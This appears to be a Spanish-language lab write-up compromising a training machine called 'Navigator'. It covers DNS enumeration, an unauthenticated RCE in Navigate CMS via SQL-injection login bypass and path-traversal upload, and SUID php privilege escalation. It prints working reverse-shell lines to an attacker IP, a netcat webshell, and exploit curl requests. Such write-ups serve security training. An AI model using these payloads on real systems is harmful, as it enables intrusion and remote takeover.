---
title: Navigator Writeup - Pentester Mentor Junior (PMJ)
date: 2026-08-14
categories:
  - Writeup
  - PMJ
tags:
  - Writeup
  - PMJ
  - Linux
image: /assets/img/commons/NavigatorWriteup/navigator_banner.png
---

URL: [https://we.tl/t-aFtDaZqZIZ](https://we.tl/t-aFtDaZqZIZ)

URL2: [https://drive.google.com/file/d/1ixM_lrE-Pg14Wu5hwJiWRTHi5Cg8dvjL/view?usp=share_link](https://drive.google.com/file/d/1ixM_lrE-Pg14Wu5hwJiWRTHi5Cg8dvjL/view?usp=share_link)

En esta ocasión estaré resolviendo la máquina **Navigator**, una máquina Linux de dificultad **Media** perteneciente a la certificación **Pentester Mentor Junior (PMJ)** de la academia **Hacker Mentor**.

El objetivo de este laboratorio es enumerar los servicios expuestos (incluyendo un servidor DNS que resulta clave para descubrir un dominio interno), identificar y explotar una vulnerabilidad de **RCE no autenticada** en un CMS llamado **Navigate CMS**, y finalmente escalar privilegios abusando de un binario con permisos mal configurados.

# Reconocimiento

Antes de arrancar, verifiqué que la máquina objetivo estuviera activa dentro de la red y anoté la IP correspondiente al laboratorio, junto con mi IP de Kali para las conexiones de vuelta.

# Escaneo

## Escaneo de servicios y versiones

Lancé un primer escaneo con `nmap` para identificar los puertos abiertos, los servicios y sus versiones:

```bash
sudo nmap -sVC --min-rate 6000 -v -p22,53,80 IP -oG version
```

![nmap_puertos](/assets/img/commons/NavigatorWriteup/nmap_puertos.png)

Los resultados me mostraron tres puertos abiertos: **22 (ssh, OpenSSH 7.9p1 Debian)**, **53 (domain, ISC BIND 9.11.5)** y **80 (http, nginx 1.14.2)**.

## Escaneo con scripts de categoría vuln

Complementé el escaneo con los scripts NSE de categoría `vuln` sobre los mismos puertos:

```bash
sudo nmap -sV --script="vuln" --min-rate 6000 -v -p22,53,80 IP -oG vulns
```

![nmap_vulns](/assets/img/commons/NavigatorWriteup/nmap_vulns.png)

El script `vulners` me mostró varios CVEs asociados a la versión de OpenSSH 7.9p1, en su mayoría de carácter informativo. También noté que el script `http-vuln-cve2011-3192` marcaba el servidor web como **VULNERABLE** a un DoS por filtro de byte ranges (CVE-2011-3192), aunque no confirmó vulnerabilidades de tipo XSS almacenado, XSS basado en DOM ni CSRF.

# Enumeración

## Fuzzing inicial sobre el puerto 80

Comencé haciendo fuzzing de directorios sobre el servicio web principal:

```bash
gobuster dir -u http://192.168.68.73/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -b404 -re
```

![gobuster_navabout](/assets/img/commons/NavigatorWriteup/gobuster_navabout.png)

Encontré una ruta llamada `/navabout`. Antes de acceder desde el navegador (ya que podía llegar a descargar un archivo y potencialmente comprometer mi propia máquina), preferí revisar el contenido con `curl`:

```bash
curl http://192.168.68.73/navabout
```

![curl_navabout_mensaje](/assets/img/commons/NavigatorWriteup/curl_navabout_mensaje.png)

El resultado fue básicamente un mensaje "troll" dejado por el administrador de la máquina, indicándome que el directory busting no me iba a llevar a ningún lado en ese sitio en particular. Tomé nota de esto y decidí cambiar de estrategia.

## Aprovechando el servicio DNS (puerto 53)

Como tenía el puerto **53** abierto, decidí revisar si el servidor DNS me podía ayudar a identificar equipos internos, el dominio real de la máquina, o a qué nombres respondían los servidores.

Primero probé si el servidor permitía resolver dominios externos (lo cual confirmó que aceptaba consultas recursivas, aunque sin aportar información directa sobre el objetivo):

```bash
nslookup cisco.com 192.168.68.73
```

![nslookup_cisco_prueba](/assets/img/commons/NavigatorWriteup/nslookup_cisco_prueba.png)

Luego intenté un enfoque más útil para este caso: una consulta de **resolución inversa (PTR)** sobre el propio servidor, usando `dnsrecon`:

```bash
dnsrecon -n 192.168.68.73 -r 127.0.0.0/24
```

![dnsrecon_ptr_navigator](/assets/img/commons/NavigatorWriteup/dnsrecon_ptr_navigator.png)

Esto me reveló un registro PTR: **`navigator.hm`**. Al intentar acceder a este sitio de inmediato me encontré con un error, ya que el dominio no estaba resuelto ni de forma local ni externa:

```bash
ping navigator.hm
```

![ping_navigator_fail](/assets/img/commons/NavigatorWriteup/ping_navigator_fail.png)

## Montando el dominio localmente

Para que mi máquina resolviera `navigator.hm` hacia la IP del objetivo, edité mi archivo `/etc/hosts`:

```bash
cat /etc/hosts
sudo gedit /etc/hosts
```

![edicion_etc_hosts](/assets/img/commons/NavigatorWriteup/edicion_etc_hosts.png)

Agregué la línea correspondiente asociando la IP de la máquina con el dominio `navigator.hm`:

![etc_hosts_editado](/assets/img/commons/NavigatorWriteup/etc_hosts_editado.png)

(Si el laboratorio se estuviera resolviendo desde Windows, el equivalente sería editar el archivo `C:\Windows\System32\drivers\etc\hosts`).

![hosts_windows_referencia](/assets/img/commons/NavigatorWriteup/hosts_windows_referencia.png)

Con el cambio aplicado, el `ping` ya respondía correctamente:

```bash
ping navigator.hm
```

![ping_navigator_exitoso](/assets/img/commons/NavigatorWriteup/ping_navigator_exitoso.png)

## Exploración de navigator.hm

Accedí por navegador a `http://navigator.hm` y me encontré con una página de **phpinfo()**, la cual filtraba información como la versión de PHP (**7.3.27-1~deb10u1**) y detalles del sistema (**Linux navigator 4.19.0-16-amd64**).

![phpinfo_navigator_hm](/assets/img/commons/NavigatorWriteup/phpinfo_navigator_hm.png)

Continué el fuzzing, esta vez apuntando directamente al dominio:

```bash
gobuster dir -u http://navigator.hm/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -b404 -re
```

![gobuster_navigate](/assets/img/commons/NavigatorWriteup/gobuster_navigate.png)

Encontré la ruta `/navigate`, que resultó ser el panel de login de un CMS llamado **Navigate CMS**.

![login_navigate_cms](/assets/img/commons/NavigatorWriteup/login_navigate_cms.png)

Repetí el fuzzing sobre esta nueva ruta para profundizar un poco más:

```bash
gobuster dir -u http://navigator.hm/navigate -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -b404,403 -re
```

![gobuster_navigate_readme](/assets/img/commons/NavigatorWriteup/gobuster_navigate_readme.png)

Esto me llevó a un archivo `README`:

```bash
curl http://navigator.hm/navigate/README
```

![curl_readme_navigate](/assets/img/commons/NavigatorWriteup/curl_readme_navigate.png)

Esto confirmó que efectivamente se trataba de **Navigate CMS**, e incluía un enlace a una demo pública de la aplicación (`demo.navigatecms.com`):

![demo_navigatecms](/assets/img/commons/NavigatorWriteup/demo_navigatecms.png)

La cual revisé para entender un poco mejor la estructura y el panel de administración del CMS:

![demo_navigatecms_dashboard](/assets/img/commons/NavigatorWriteup/demo_navigatecms_dashboard.png)

# Explotación

## Identificación de la versión y búsqueda de exploits

Utilicé `whatweb` sobre la página de login para confirmar detalles técnicos del sitio:

```bash
whatweb http://navigator.hm/navigate/login.php
```

![whatweb_login_navigate](/assets/img/commons/NavigatorWriteup/whatweb_login_navigate.png)

Además, intenté un inicio de sesión de prueba (que obviamente falló) solo para poder ver el pie de página del formulario, el cual confirmó la versión exacta del CMS:

![version_navigate_cms_footer](/assets/img/commons/NavigatorWriteup/version_navigate_cms_footer.png)

**Navigate CMS v2.8, © 2023**. Con la versión confirmada, busqué exploits públicos disponibles:

```bash
searchsploit navigate
```

![searchsploit_navigate](/assets/img/commons/NavigatorWriteup/searchsploit_navigate.png)

Entre los resultados apareció una opción bastante llamativa: **Navigate CMS - (Unauthenticated) Remote Code Execution (Metasploit)** (EDB-ID 45561), es decir, un módulo de Metasploit que no requiere autenticación previa.

## Explotación con Metasploit

Cargué el módulo correspondiente y revisé sus opciones:

```bash
msf6 > use exploit/multi/http/navigate_cms_rce
msf6 exploit(multi/http/navigate_cms_rce) > show options
```

![metasploit_navigate_rce_opciones](/assets/img/commons/NavigatorWriteup/metasploit_navigate_rce_opciones.png)

Configuré los parámetros necesarios y lancé el exploit:

```bash
set rhosts navigator.hm
set lport 9191
run
```

![metasploit_navigate_rce_ejecucion](/assets/img/commons/NavigatorWriteup/metasploit_navigate_rce_ejecucion.png)

El módulo confirmó primero que el objetivo era vulnerable (`check`), y al ejecutarlo realizó un **bypass del login**, subió un payload y disparó su ejecución, obteniendo una sesión de **Meterpreter**; el propio `sysinfo` confirmó el sistema operativo del objetivo (Linux navigator 4.19.0-16-amd64).

## Revisión de permisos y mejora de la shell

Al tratarse de una ejecución remota de código vía PHP, la sesión de Meterpreter contaba con muy pocas herramientas disponibles. Terminé usando `shell` para obtener una consola básica:

```bash
meterpreter > shell
whoami
cd /home
ls
```

![meterpreter_shell_whoami_home](/assets/img/commons/NavigatorWriteup/meterpreter_shell_whoami_home.png)

Confirmé que estaba operando como `www-data`, y de paso identifiqué un usuario del sistema llamado **denisse**.

Como contaba con permisos de ejecución, decidí generar una reverse shell más completa apoyándome en [revshells.com](https://www.revshells.com) (payload `PHP exec`), indicando mi IP y un puerto de escucha:

```php
php -r '$sock=fsockopen("192.168.68.74",5050);exec("sh <&3 >&3 2>&3");'
```

![generador_reverse_shell_php](/assets/img/commons/NavigatorWriteup/generador_reverse_shell_php.png)

```bash
nc -lvnp 5050
```

![conexion_reverse_shell_5050](/assets/img/commons/NavigatorWriteup/conexion_reverse_shell_5050.png)

Con la conexión establecida, estabilicé la shell de la forma habitual (`stty raw -echo; fg`, `reset`, y fijando `TERM`/`SHELL`):

![estabilizar_shell](/assets/img/commons/NavigatorWriteup/estabilizar_shell.png)

## Búsqueda manual de credenciales

Como ya tenía una shell más cómoda, revisé el contenido del directorio personal de `denisse`, donde encontré la primera bandera:

```bash
ls /home
cd denisse
ls
```

![bandera1_denisse](/assets/img/commons/NavigatorWriteup/bandera1_denisse.png)

Al no encontrar nada relevante ejecutando LinPEAS desde este punto (dado que operaba con un usuario incluso más limitado que `www-data`), opté por hacer una búsqueda manual. Recordando que la página de `phpinfo()` inicial me había mostrado la ruta base de la aplicación (`/var/www`), me moví hacia ahí para revisar archivos de configuración.

En la ruta `/var/www/navigator.hm/navigate/cfg/globals.php` encontré las credenciales de conexión a la base de datos:

```bash
cat globals.php
```

![globals_php_credenciales](/assets/img/commons/NavigatorWriteup/globals_php_credenciales.png)

Concretamente, usuario `denisse` y contraseña `H4x0r` para la base de datos `navigate`.

## Movimiento lateral por SSH

Intenté reutilizar estas credenciales para conectarme por SSH como `denisse`. En el primer intento me encontré con una advertencia de cambio de host (algo típico en entornos de laboratorio que se reinician con frecuencia):

```bash
ssh denisse@192.168.68.73
```

![error_known_hosts](/assets/img/commons/NavigatorWriteup/error_known_hosts.png)

La solucioné simplemente ejecutando el comando que el propio mensaje de error recomendaba:

```bash
ssh-keygen -f "/home/hmstudent/.ssh/known_hosts" -R "192.168.68.73"
```

![ssh_keygen_remove_host](/assets/img/commons/NavigatorWriteup/ssh_keygen_remove_host.png)

Con eso resuelto, la conexión funcionó sin problema, confirmando la **reutilización de credenciales** entre la base de datos y el sistema:

```bash
ssh denisse@192.168.68.73
```

![ssh_login_denisse](/assets/img/commons/NavigatorWriteup/ssh_login_denisse.png)

# Escalada de privilegios

## Búsqueda de binarios SUID

Ya como `denisse`, revisé qué binarios contaban con el bit SUID activo, y de paso intenté usar `sudo`:

```bash
find / -perm -4000 2>/dev/null
sudo
```

![find_suid_denisse](/assets/img/commons/NavigatorWriteup/find_suid_denisse.png)

Me encontré con que `sudo` ni siquiera estaba instalado en el sistema (`command not found`), así que esa vía quedaba descartada de inmediato. Entre los binarios con SUID encontré `/usr/bin/php7.3`, algo que no debería tener este bit activo en una configuración normal. Esto me hizo sospechar de una mala práctica por parte de quien configuró la máquina, probablemente asignando permisos `777` de forma general.

## Explotación del binario php7.3 con SUID

Consulté [GTFOBins](https://gtfobins.github.io/gtfobins/php/#suid) para la técnica correspondiente y la apliqué directamente:

```bash
/usr/bin/php7.3 -r "pcntl_exec('/bin/sh', ['-p']);"
```

![explotacion_php_suid](/assets/img/commons/NavigatorWriteup/explotacion_php_suid.png)

**¡Listo, ya era root!** Dentro de `/root` encontré la segunda bandera del reto (`bandera2.txt`).

# Camino alterno de explotación (sin Metasploit)

Como parte de la investigación, también documenté una vía manual para llegar a `www-data` sin depender del módulo de Metasploit, aprovechando el mismo exploit público que respalda al módulo (EDB-ID [45561](https://www.exploit-db.com/exploits/45561)), pero replicando manualmente su lógica de **bypass de login por inyección SQL** combinado con **Path Traversal** en la subida de archivos.

## Analizando la cookie de sesión

Usando la extensión de navegador [Cookie-Editor](https://chrome.google.com/webstore/detail/cookie-editor/hlkenndednhfkekhgcdicdfddnkalmdm), inspeccioné la cookie que se genera al cargar la página de login:

![cookie_editor_nvsid](/assets/img/commons/NavigatorWriteup/cookie_editor_nvsid.png)

Confirmé que podía observar y regenerar esta cookie directamente por consola, sin necesidad del navegador:

```bash
curl http://navigator.hm/navigate/login.php -I
```

![curl_cookie_nvsid](/assets/img/commons/NavigatorWriteup/curl_cookie_nvsid.png)

## Bypass de autenticación y Path Traversal

Aprovechando esta sesión, el siguiente paso era realizar una petición de login con una inyección SQL para forzar el bypass, y capturar la cookie válida generada en la respuesta:

```bash
curl -X POST "http://navigator.hm/navigate/login.php" -b "navigate-user=\" OR TRUE--%20" -I -s | grep "NVSID_"
```

![bypass_sqli_cookie](/assets/img/commons/NavigatorWriteup/bypass_sqli_cookie.png)

Para optimizar el flujo, afiné este mismo comando con `grep -E`, `cut` y `sort -u`, de forma que la salida quedara reducida únicamente al par cookie=valor, lista para reutilizarse directamente en el siguiente paso del script:

![script_cookie_optimizado](/assets/img/commons/NavigatorWriteup/script_cookie_optimizado.png)

Con esta sesión válida, era posible subir un archivo aprovechando una vulnerabilidad de **Path Traversal** en el endpoint de subida de archivos del CMS. Preparé un archivo con una pequeña webshell en PHP:

```php
<?php
    system("nc -e /bin/bash 192.168.68.74 9090");
?>
```

![webshell_imagen_jpg](/assets/img/commons/NavigatorWriteup/webshell_imagen_jpg.png)

Y lo subí especificando, mediante el parámetro `id`, una ruta relativa que apuntaba fuera del directorio esperado de subida (`../../navigate_info.php`), de forma que el archivo terminara sobrescribiendo un `.php` legítimo y ejecutable directamente desde la web:

```bash
curl -X POST "http://navigator.hm/navigate/navigate_upload.php" -H "Content-type:multipart/form-data" -F "name=imagen.jpg" -F "session_id=COOKIE_GENERADA" -F "engine=picnik" -F "id=../../navigate_info.php" -F "file=@imagen.jpg"
```

![curl_upload_payload](/assets/img/commons/NavigatorWriteup/curl_upload_payload.png)

Y para disparar la ejecución, simplemente accedí al archivo resultante, estando previamente en escucha:

```bash
curl "http://navigator.hm/navigate/navigate_info.php" -I -s
nc -lvnp 9090
```

![trigger_webshell_navigate_info](/assets/img/commons/NavigatorWriteup/trigger_webshell_navigate_info.png)

Obtuve conexión como `www-data`, confirmando que esta vía manual también resultaba efectiva.

## Automatizando el proceso

Todo este flujo (bypass del login, subida del payload vía Path Traversal, y ejecución remota de comandos) lo encontré ya automatizado en un script (`navigate_RCE.sh`) compartido por uno de los profesores de Hacker Mentor. Lo ejecuté directamente contra el dominio:

```bash
./navigate_RCE.sh navigator.hm
```

![script_navigate_rce_ejecucion](/assets/img/commons/NavigatorWriteup/script_navigate_rce_ejecucion.png)

El script se encarga de generar la sesión, subir el payload y dejar disponible una especie de "webshell" interactiva por consola. La limitación que encontré con este script es que **no mantiene estado entre comandos** (cada petición es independiente), por lo que comandos como `cd` no tienen ningún efecto persistente.

Para solucionar esto, simplemente usé esa ejecución de comandos para lanzar, una vez más, una reverse shell generada con revshells.com (payload `PHP exec`):

![revshells_alterna](/assets/img/commons/NavigatorWriteup/revshells_alterna.png)

```bash
nc -lvnp 5050
```

![reverse_shell_final_alterna](/assets/img/commons/NavigatorWriteup/reverse_shell_final_alterna.png)

Obteniendo así una shell real donde `cd` y el resto de comandos sí se comportaban de forma esperada, y con la ventaja adicional de generar bastante menos ruido en los logs del servidor.

# Conclusión

La máquina **Navigator** combina de forma interesante la enumeración de un servicio DNS poco habitual con la explotación de un CMS vulnerable:

1. Un **fuzzing web tradicional** resultó ser, literalmente, un callejón sin salida (tal como me lo advirtió el mensaje dejado por el administrador de la máquina en `/navabout`).
2. El verdadero punto de entrada estuvo en el **puerto 53 (DNS)**: una consulta de resolución inversa me permitió descubrir el dominio interno `navigator.hm`, el cual tuve que mapear manualmente en mi archivo `/etc/hosts` para poder acceder correctamente al sitio.
3. La enumeración sobre este nuevo dominio reveló **Navigate CMS v2.8**, para el cual existe un módulo de **RCE no autenticado en Metasploit**, además de una vía manual basada en un **bypass de login por inyección SQL** combinado con **Path Traversal** en la subida de archivos.
4. Una vez dentro como `www-data`, la búsqueda manual de credenciales en los archivos de configuración de la aplicación me permitió acceder por SSH como el usuario `denisse`, gracias a una **reutilización de contraseñas**.
5. Finalmente, un binario `php7.3` con el bit **SUID mal configurado** (permisos `777`) me permitió escalar privilegios hasta `root` de forma casi inmediata.

Este recorrido me dejó varias lecciones claras: la enumeración no debe limitarse únicamente al servicio web más obvio, ya que otros servicios como DNS pueden esconder información crítica; mantener actualizado el software de terceros (como un CMS) es fundamental, sobre todo cuando existen exploits públicos de RCE no autenticada; y, una vez más, se confirma el riesgo de reutilizar contraseñas entre distintos servicios y de asignar permisos excesivos a binarios del sistema.
